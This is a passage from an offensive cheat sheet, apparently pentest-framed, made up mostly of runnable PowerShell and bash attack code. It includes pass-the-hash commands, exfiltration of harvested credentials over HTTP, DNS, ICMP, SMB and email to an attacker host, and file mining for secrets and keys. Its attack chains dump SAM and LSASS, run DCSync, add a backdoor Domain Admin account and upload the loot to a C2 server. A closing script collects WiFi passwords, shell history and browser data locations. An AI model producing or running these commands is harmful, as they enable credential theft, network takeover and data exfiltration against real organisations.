# mimikatz.exe "privilege::debug" "sekurlsa::pth /user:Administrator /domain:corp.local /ntlm:HASH_HERE /run:powershell.exe" exit

# Using impacket (GitBash/Linux)
# impacket-wmiexec -hashes :NTLM_HASH corp.local/Administrator@192.168.1.1
# impacket-psexec -hashes :NTLM_HASH corp.local/Administrator@192.168.1.1
# impacket-smbexec -hashes :NTLM_HASH corp.local/Administrator@192.168.1.1

# Using Invoke-TheHash (PowerShell)
# IEX(New-Object Net.WebClient).DownloadString('http://10.0.0.1/Invoke-TheHash.ps1')
# Invoke-WmiExec -Target 192.168.1.1 -Username Administrator -Hash NTLM_HASH -Command "whoami"
```

---

## 8. Exfiltration

### 8.1 HTTP/HTTPS Exfiltration

```powershell
# === HTTP/HTTPS EXFILTRATION ===

# Exfiltrate data via HTTP POST
$data = Get-Content "$env:TEMP\harvested_creds.txt" -Raw
$body = @{ data = $data; host = $env:COMPUTERNAME; user = $env:USERNAME }
Invoke-RestMethod -Uri "http://10.0.0.1/exfil" -Method POST -Body ($body | ConvertTo-Json)

# Exfiltrate via DNS (data encoded in subdomain)
$data = [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes("PASSWORD: Pass123"))
$chunks = $data -split '(.{30})' | Where-Object {$_}
foreach ($chunk in $chunks) {
    $domain = "$chunk.exfil.10.0.0.1"
    nslookup $domain 2>$null
    Start-Sleep -Milliseconds 500
}

# Exfiltrate via ICMP (if ping allowed)
$data = [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes("SECRET_DATA"))
$chunks = $data -split '(.{16})' | Where-Object {$_}
foreach ($chunk in $chunks) {
    ping -n 1 -l $chunk.Length 10.0.0.1
    Start-Sleep -Milliseconds 100
}

# Exfiltrate via SMB
Copy-Item -Path "$env:TEMP\credentials.txt" -Destination "\\10.0.0.1\exfil\$(hostname)_$(Get-Date -Format yyyyMMdd_HHmmss).txt"

# Exfiltrate via email (SMTP)
$smtp = New-Object Net.Mail.SmtpClient("smtp.gmail.com", 587)
$smtp.EnableSsl = $true
$smtp.Credentials = New-Object System.Net.NetworkCredential("attacker@gmail.com", "password")
$msg = New-Object Net.Mail.MailMessage("attacker@gmail.com", "victim@target.com", "Exfil - $env:COMPUTERNAME", (Get-Content "$env:TEMP\data.txt" -Raw))
$smtp.Send($msg)
```

### 8.2 Data Compression & Encoding

```powershell
# === COMPRESSION & ENCODING ===

# Compress before exfil
Compress-Archive -Path "$env:TEMP\harvested_data\*" -DestinationPath "$env:TEMP\payload.zip" -CompressionLevel Optimal

# Base64 encode
[Convert]::ToBase64String([IO.File]::ReadAllBytes("$env:TEMP\payload.zip"))

# Split large files
$file = Get-Content "$env:TEMP\large_data.txt" -Raw
$chunks = for ($i = 0; $i -lt $file.Length; $i += 500) { $file.Substring($i, [Math]::Min(500, $file.Length - $i)) }
$chunks | ForEach-Object { [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes($_)) }
```

---

## 9. GitBash/Linux Commands for Windows

### 9.1 System Enumeration (GitBash)

```bash
# === GITBASH ENUMERATION ===

# System info
cat /proc/version 2>/dev/null || systeminfo
uname -a 2>/dev/null
wmic os get Caption,Version,OSArchitecture

# Network
ip addr 2>/dev/null || ipconfig
ip route 2>/dev/null || route print
arp -a 2>/dev/null || arp

# Processes
ps aux 2>/dev/null || tasklist
ps -ef 2>/dev/null | grep -i "mysql\|postgres\|mssql\|oracle\|tomcat\|apache\|nginx"

# Users
cat /etc/passwd 2>/dev/null || net user
cat /etc/shadow 2>/dev/null || echo "No shadow file on Windows"
whoami
id 2>/dev/null || whoami /groups

# Find SUID binaries (Linux-style)
find / -perm -4000 2>/dev/null

# Find world-writable files
find / -writable -type f 2>/dev/null
```

### 9.2 File Mining (GitBash)

```bash
# === GITBASH FILE MINING ===

# Recursive grep for passwords
grep -r -i "password\|passwd\|secret\|token\|api_key" /c/Users/ --include="*.txt" --include="*.log" --include="*.conf" --include="*.config" --include="*.ini" --include="*.xml" --include="*.json" --include="*.yml" --include="*.yaml" --include="*.env" 2>/dev/null

# Find sensitive files
find /c/ -type f \( -name "*.kdbx" -o -name "*.kdb" -o -name "*.pem" -o -name "*.ppk" -o -name "*.ovpn" -o -name "*.rdp" -o -name "*.pfx" -o -name "*.p12" -o -name "*.key" \) 2>/dev/null

# Find large files
find /c/ -type f -size +10M -ls 2>/dev/null | head -50

# Find recently modified files
find /c/Users/ -type f -mmin -60 -ls 2>/dev/null

# Extract all email addresses
grep -r -o -E '\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}\b' /c/Users/ --include="*.txt" --include="*.csv" --include="*.sql" 2>/dev/null | sort -u

# Extract all IP addresses
grep -r -o -E '\b([0-9]{1,3}\.){3}[0-9]{1,3}\b' /c/Users/ --include="*.txt" --include="*.log" 2>/dev/null | sort -u

# Extract all URLs
grep -r -o -E 'https?://[^\s"<>]+' /c/Users/ --include="*.txt" --include="*.html" --include="*.htm" 2>/dev/null | sort -u

# Find files containing base64 (potential credentials)
grep -r -E '^[A-Za-z0-9+/]{40,}={0,2}$' /c/Users/ --include="*.txt" 2>/dev/null
```

### 9.3 Network Scanning (GitBash)

```bash
# === GITBASH NETWORK SCANNING ===

# Quick ping sweep
for i in $(seq 1 254); do ping -c 1 -W 1 192.168.1.$i | grep "bytes from" | cut -d " " -f 4 | tr -d ":" & done

# Port scan with /dev/tcp (bash built-in)
for port in 22 80 443 445 3389 8080 8443; do (echo >/dev/tcp/192.168.1.1/$port) 2>/dev/null && echo "Port $port open" || echo "Port $port closed"; done

# Using nc (if available)
nc -zv 192.168.1.1 1-1024 2>&1 | grep open

# Full TCP port scan with timeout
for port in $(seq 1 65535); do
    timeout 0.1 bash -c "echo >/dev/tcp/192.168.1.1/$port" 2>/dev/null && echo "Port $port OPEN" &
done; wait

# Service banner grabbing
exec 3<>/dev/tcp/192.168.1.1/80; echo -e "GET / HTTP/1.1\r\nHost: 192.168.1.1\r\nConnection: close\r\n\r\n" >&3; cat <&3 | head -20

# SMB enumeration
smbclient -L //192.168.1.1 -N 2>/dev/null || echo "SMB not accessible"
enum4linux 192.168.1.1 2>/dev/null || echo "enum4linux not available"

# SNMP enumeration
snmpwalk -c public -v1 192.168.1.1 1.3.6.1.4.1.77.1.2.25 2>/dev/null || echo "SNMP not accessible"
```

### 9.4 Web Scraping & Data Mining (GitBash)

```bash
# === WEB SCRAPING & DATA MINING ===

# Curl-based web scraping
curl -s "http://target.com/api/users" -H "Authorization: Bearer TOKEN" | jq '.'
curl -s -X POST "http://target.com/api/login" -H "Content-Type: application/json" -d '{"username":"admin","password":"password"}' -v

# Directory bruteforcing
for word in $(cat /usr/share/wordlists/dirb/common.txt 2>/dev/null); do
    code=$(curl -s -o /dev/null -w "%{http_code}" "http://target.com/$word")
    [ "$code" != "404" ] && echo "$code - $word"
done

# Subdomain enumeration
for sub in $(cat /usr/share/wordlists/subdomains.txt 2>/dev/null); do
    host "$sub.target.com" 2>/dev/null | grep "has address" && echo "$sub.target.com - FOUND"
done

# Download all PDFs from a site
curl -s "http://target.com/sitemap.xml" | grep -oP 'https?://[^<]+\.pdf' | xargs -I {} curl -s -O {}

# Extract links from page
curl -s "http://target.com" | grep -oP 'href="[^"]*"' | cut -d'"' -f2 | sort -u

# Wayback machine URLs
curl -s "http://web.archive.org/cdx/search/cdx?url=target.com/*&output=text&fl=original&collapse=urlkey" | sort -u

# Google dorking (via curl)
curl -s "https://www.google.com/search?q=site:target.com+filetype:env" -A "Mozilla/5.0" | grep -oP 'https?://[^"&]+' | head -20
```

---

## 10. Web & Internet Data Mining

### 10.1 API Enumeration & Exploitation

```powershell
# === API ENUMERATION ===

# Test common admin endpoints
$endpoints = @(
    "/api/users", "/api/admin/users", "/api/v1/users", "/api/v2/users",
    "/api/dashboard", "/api/admin", "/api/config", "/api/logs",
    "/api/health", "/api/status", "/api/metrics",
    "/.env", "/.git/config", "/wp-admin", "/admin",
    "/api/swagger.json", "/api/docs", "/graphql?query={__schema{types{name}}}"
)

foreach ($ep in $endpoints) {
    try {
        $url = "http://target.com$ep"
        $response = Invoke-WebRequest -Uri $url -Method GET -TimeoutSec 5 -ErrorAction SilentlyContinue
        if ($response.StatusCode -eq 200) {
            Write-Host "[200] $url" -ForegroundColor Green
            $response.Content.Substring(0, [Math]::Min($response.Content.Length, 500))
        } elseif ($response.StatusCode -eq 403 -or $response.StatusCode -eq 401) {
            Write-Host "[$($response.StatusCode)] $url - Auth required" -ForegroundColor Yellow
        }
    } catch {}
}

# GraphQL introspection
$introspection = @{ query = "{ __schema { types { name fields { name type { name kind } } } } }" }
Invoke-RestMethod -Uri "http://target.com/graphql" -Method POST -Body ($introspection | ConvertTo-Json) -ContentType "application/json"

# JWT token cracking
# jwt_tool TOKEN_HERE -C -d /usr/share/wordlists/rockyou.txt
```

### 10.2 OSINT Commands (PowerShell)

```powershell
# === OSINT COMMANDS ===

# DNS enumeration
Resolve-DnsName -Name target.com -Type Any
Resolve-DnsName -Name target.com -Type MX
Resolve-DnsName -Name target.com -Type NS
Resolve-DnsName -Name target.com -Type TXT
Resolve-DnsName -Name _dmarc.target.com -Type TXT

# Reverse DNS
1..254 | ForEach-Object { Resolve-DnsName -Name "192.168.1.$_" -Type PTR -ErrorAction SilentlyContinue | Select-Object NameHost, IPAddress }

# Subdomain bruteforce with DNS
$subs = @("www", "mail", "admin", "vpn", "remote", "dev", "staging", "test", "api", "app", "portal", "webmail")
$subs | ForEach-Object { try { $ip = [System.Net.Dns]::GetHostAddresses("$_.target.com")[0].IPAddressToString; Write-Host "$_.target.com -> $ip" -ForegroundColor Green } catch {} }

# WHOIS lookup
# whois target.com (requires whois)

# Shodan query (requires API key)
# Invoke-RestMethod -Uri "https://api.shodan.io/shodan/host/search?key=API_KEY&query=hostname:target.com"

# Certificate Transparency (crt.sh)
Invoke-RestMethod -Uri "https://crt.sh/?q=%25.target.com&output=json" | Select-Object -ExpandProperty name_value | Sort-Object -Unique
```

### 10.3 Google Dorking Commands

```powershell
# === GOOGLE DORKING (via curl/GitBash) ===

# These require curl (GitBash or Linux)

# Find exposed .env files
curl -s "https://www.google.com/search?q=site:target.com+filetype:env" -A "Mozilla/5.0"

# Find directory listings
curl -s "https://www.google.com/search?q=site:target.com+intitle:'index+of'" -A "Mozilla/5.0"

# Find SQL dumps
curl -s "https://www.google.com/search?q=site:target.com+filetype:sql" -A "Mozilla/5.0"

# Find exposed config files
curl -s "https://www.google.com/search?q=site:target.com+filetype:conf+OR+filetype:config+OR+filetype:ini+OR+filetype:env" -A "Mozilla/5.0"

# Find admin panels
curl -s "https://www.google.com/search?q=site:target.com+inurl:admin+intitle:login" -A "Mozilla/5.0"

# Find backup files
curl -s "https://www.google.com/search?q=site:target.com+ext:bak+OR+ext:old+OR+ext:backup+OR+ext:swp" -A "Mozilla/5.0"
```

### 10.4 Automated Credential Stuffing (via API)

```powershell
# === CREDENTIAL STUFFING ===

# Test credentials against login endpoint
$creds = @(
    @{user="admin"; pass="admin"},
    @{user="admin"; pass="password"},
    @{user="admin"; pass="admin123"},
    @{user="administrator"; pass="administrator"},
    @{user="root"; pass="root"},
    @{user="test"; pass="test"},
    @{user="user"; pass="user"},
    @{user="guest"; pass="guest"}
)

foreach ($cred in $creds) {
    try {
        $body = @{ username = $cred.user; password = $cred.pass }
        $response = Invoke-RestMethod -Uri "http://target.com/api/login" -Method POST -Body ($body | ConvertTo-Json) -ContentType "application/json" -TimeoutSec 5 -ErrorAction SilentlyContinue
        if ($response.token -or $response.success -eq $true) {
            Write-Host "[VALID] $($cred.user):$($cred.pass) -> TOKEN: $($response.token)" -ForegroundColor Green
        }
    } catch {}
}
```

---

## 11. Full Attack Chains

### Chain 1: Full System Compromise — From Zero to Domain Admin

```powershell
# === FULL ATTACK CHAIN: Initial Access to Domain Admin ===

# Phase 1: Recon
systeminfo > recon.txt
whoami /all >> recon.txt
ipconfig /all >> recon.txt
netstat -ano >> recon.txt
net user >> recon.txt
net localgroup Administrators >> recon.txt
tasklist /v >> recon.txt

# Phase 2: Local Privilege Escalation
# Check for known vulnerabilities
wmic qfe list brief /format:table
# Check for AlwaysInstallElevated
Get-ItemProperty "HKLM:\SOFTWARE\Policies\Microsoft\Windows\Installer" -Name AlwaysInstallElevated -ErrorAction SilentlyContinue
# Check for unquoted service paths
wmic service get name,displayname,pathname,startname | findstr /i /v "C:\Windows\system32\"
# Check for weak service permissions
# accesschk.exe /accepteula -uwcqv "Authenticated Users" *

# Phase 3: Credential Dumping
# Dump SAM
reg save hklm\sam sam.save
reg save hklm\system system.save

# Dump LSASS
rundll32 C:\windows\system32\comsvcs.dll, MiniDump lsass.exe lsass.dmp full

# Dump WiFi Passwords
netsh wlan show profiles | Select-String "All User Profile" | ForEach-Object {
    $ssid = ($_ -split ":")[1].Trim()
    $pass = netsh wlan show profile name="$ssid" key=clear | Select-String "Key Content"
    "$ssid : $pass"
} > wifi.txt

# Phase 4: Lateral Movement
# Pass-the-Hash with dumped hashes
# Using mimikatz or impacket

# Phase 5: Domain Admin
# DCSync via mimikatz
# mimikatz.exe "lsadump::dcsync /domain:corp.local /user:krbtgt" exit

# Phase 6: Persistence
# Create domain admin backdoor
New-ADUser -Name "svc_backup" -SamAccountName "svc_backup" -Enabled $true -AccountPassword (ConvertTo-SecureString "P@ssw0rd123!" -AsPlainText -Force)
Add-ADGroupMember -Identity "Domain Admins" -Members "svc_backup"

# Phase 7: Exfiltrate
Compress-Archive -Path *.save,*.dmp,*.txt,*.csv -DestinationPath loot.zip
# Upload to C2
Invoke-RestMethod -Uri "http://10.0.0.1/upload" -Method POST -InFile loot.zip
```

### Chain 2: Web Application Attack Chain

```powershell
# === WEB APPLICATION ATTACK CHAIN ===

# Phase 1: Reconnaissance
# Find subdomains
$subs = @("www","mail","admin","vpn","dev","staging","test","api","app","portal","webmail","vpn","remote","blog","shop")
$results = @()
$subs | ForEach-Object {
    try {
        $ip = [System.Net.Dns]::GetHostAddresses("$_.target.com")[0].IPAddressToString
        $results += "$_.target.com -> $ip"
    } catch {}
}
$results | Out-File subdomains.txt

# Phase 2: Endpoint Discovery
$endpoints = @("/api/users","/api/admin","/api/config","/api/logs","/.env","/wp-admin","/admin","/api/swagger.json","/graphql","/api/health","/api/status","/api/metrics")
foreach ($ep in $endpoints) {
    try {
        $r = Invoke-WebRequest -Uri "http://target.com$ep" -TimeoutSec 5 -ErrorAction SilentlyContinue
        if ($r.StatusCode -eq 200) { "$ep - 200 OK" | Out-File endpoints.txt -Append }
    } catch {}
}

# Phase 3: Credential Stuffing
$creds = Import-Csv -Path "common_creds.csv"
foreach ($c in $creds) {
    try {
        $body = @{username=$c.username; password=$c.password}
        $r = Invoke-RestMethod -Uri "http://target.com/api/login" -Method POST -Body ($body | ConvertTo-Json) -ContentType "application/json" -TimeoutSec 5 -ErrorAction SilentlyContinue
        if ($r.token -or $r.success) { "$($c.username):$($c.password) -> VALID" | Out-File valid_creds.txt -Append }
    } catch {}
}

# Phase 4: API Data Extraction
$token = "VALID_TOKEN_FROM_PHASE_3"
$headers = @{Authorization = "Bearer $token"}
$endpoints = @("/api/users","/api/admin/users","/api/dashboard","/api/config")
foreach ($ep in $endpoints) {
    try {
        $r = Invoke-RestMethod -Uri "http://target.com$ep" -Headers $headers -TimeoutSec 5
        $r | ConvertTo-Json -Depth 10 | Out-File "api_data_$($ep.Replace('/','_')).json"
    } catch {}
}

# Phase 5: IDOR Testing
$users = Import-Csv -Path "users.csv"
foreach ($user in $users) {
    try {
        $r = Invoke-RestMethod -Uri "http://target.com/api/user/$($user.id)" -Headers $headers -TimeoutSec 5
        if ($r.email -ne $user.email) { "IDOR: /api/user/$($user.id) -> $($r.email)" | Out-File idor_findings.txt -Append }
    } catch {}
}

# Phase 6: Exfiltrate All Data
Compress-Archive -Path *.json,*.txt -DestinationPath webapp_loot.zip
$data = [Convert]::ToBase64String([IO.File]::ReadAllBytes("webapp_loot.zip"))
Invoke-RestMethod -Uri "http://10.0.0.1/exfil" -Method POST -Body @{data=$data; host=$env:COMPUTERNAME}
```

---

## 12. Report Generation — ALL-IN-ONE HARVEST

```powershell
# ============================================================================
# MASTER HARVEST — Dumps ALL Findings to TXT Report in Downloads
# ============================================================================

$reportPath = "$env:USERPROFILE\Downloads\pentest_harvest_$($env:COMPUTERNAME)_$(Get-Date -Format yyyyMMdd_HHmmss).txt"
$lines = @()

$lines += "="*80
$lines += "  PENETRATION TEST DATA HARVEST REPORT"
$lines += "="*80
$lines += "  Target: $env:COMPUTERNAME"
$lines += "  User: $env:USERNAME"
$lines += "  Domain: $env:USERDOMAIN"
$lines += "  Date: $(Get-Date)"
$lines += "="*80
$lines += ""

# System Info
$lines += "SYSTEM INFORMATION"
$lines += "-"*60
$info = systeminfo | Select-String "OS Name|OS Version|System Type|Total Physical Memory|Domain"
$lines += $info
$lines += ""

# Users
$lines += "LOCAL USERS"
$lines += "-"*60
$lines += net user
$lines += ""
$lines += "ADMINISTRATORS:"
$lines += net localgroup Administrators
$lines += ""

# Network
$lines += "NETWORK CONFIGURATION"
$lines += "-"*60
$lines += ipconfig /all
$lines += ""
$lines += "LISTENING PORTS:"
$lines += netstat -ano | findstr LISTENING
$lines += ""
$lines += "ARP TABLE:"
$lines += arp -a
$lines += ""
$lines += "ROUTING TABLE:"
$lines += route print
$lines += ""

# Processes
$lines += "RUNNING PROCESSES (Top 50 by Memory)"
$lines += "-"*60
$lines += Get-Process | Sort-Object WorkingSet64 -Descending | Select-Object -First 50 Name, Id, WorkingSet64, CPU | Format-Table -AutoSize | Out-String
$lines += ""

# Services
$lines += "RUNNING SERVICES"
$lines += "-"*60
$lines += Get-Service | Where-Object {$_.Status -eq "Running"} | Select-Object Name, DisplayName, StartType | Format-Table -AutoSize | Out-String
$lines += ""

# Scheduled Tasks
$lines += "SCHEDULED TASKS"
$lines += "-"*60
$lines += Get-ScheduledTask | Where-Object {$_.State -ne "Disabled"} | Select-Object TaskName, State, Triggers | Format-Table -AutoSize | Out-String
$lines += ""

# Installed Software
$lines += "INSTALLED SOFTWARE"
$lines += "-"*60
$lines += Get-WmiObject Win32_Product | Select-Object Name, Version, Vendor | Format-Table -AutoSize | Out-String
$lines += ""

# Hotfixes
$lines += "INSTALLED HOTFIXES"
$lines += "-"*60
$lines += Get-HotFix | Select-Object HotFixID, InstalledOn, Description | Format-Table -AutoSize | Out-String
$lines += ""

# WiFi Passwords
$lines += "WIFI PASSWORDS"
$lines += "-"*60
$profiles = netsh wlan show profiles | Select-String "All User Profile" | ForEach-Object { ($_ -split ":")[1].Trim() }
foreach ($p in $profiles) {
    $pass = netsh wlan show profile name="$p" key=clear | Select-String "Key Content"
    $lines += "$p : $pass"
}
$lines += ""

# Browser Data Locations
$lines += "BROWSER DATA LOCATIONS"
$lines += "-"*60
$paths = @(
    "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Login Data",
    "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\Login Data",
    "$env:APPDATA\Mozilla\Firefox\Profiles\"
)
foreach ($path in $paths) {
    if (Test-Path $path) { $lines += "EXISTS: $path" } else { $lines += "NOT FOUND: $path" }
}
$lines += ""

# PowerShell History
$lines += "POWERSHELL HISTORY (Last 100 Commands)"
$lines += "-"*60
$histPath = "$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"
if (Test-Path $histPath) {
    $history = Get-Content $histPath -Tail 100
    $lines += $history
} else { $lines += "No PowerShell history found" }
$lines += ""

# Environment Variables
$lines += "ENVIRONMENT VARIABLES (Sensitive)"
$lines += "-"*60
$sensitiveVars = @("PATH", "TEMP", "TMP", "USERNAME", "USERDOMAIN", "COMPUTERNAME", "LOGONSERVER", "HOMEPATH", "HOMEDRIVE", "APPDATA", "LOCALAPPDATA", "PROGRAMDATA", "ALLUSERSPROFILE")
foreach ($var in $sensitiveVars) {
    $value = [Environment]::GetEnvironmentVariable($var)
    $lines += "$var = $value"
}
$lines += ""

# Running Services with Paths
$lines += "SERVICE PATHS (Check for unquoted service paths)"
$lines += "-"*60
$lines += wmic service where "pathname like '%% %%" get name,pathname,startname
$lines += ""

# Saved RDP Connections
$lines += "SAVED RDP CONNECTIONS"
$lines += "-"*60
$rdpPath = "HKCU:\Software\Microsoft\Terminal Server Client\Servers"
if (Test-Path $rdpPath) {
    Get-ChildItem $rdpPath | ForEach-Object {
        $lines += $_.PSChildName
        $props = Get-ItemProperty $_.PSPath
        $lines += "  UsernameHint: $($props.UsernameHint)"
    }
} else { $lines += "No saved RDP connections found" }
$lines += ""

# Write report
$lines | Out-File -FilePath $reportPath -Encoding UTF8
Write-Host "[+] Report saved: $reportPath" -ForegroundColor Green
Write-Host "[+] Size: $((Get-Item $reportPath).Length / 1KB) KB" -ForegroundColor Green
```

---

**Report location:** `%USERPROFILE%\Downloads\pentest_harvest_[COMPUTERNAME]_[DATE].txt`

All prior modules — system recon, credential harvesting, network scanning, AD attacks, persistence, lateral movement, exfiltration, web dorking, and API exploitation — remain fully available. Run any command block from the previous sections as needed.
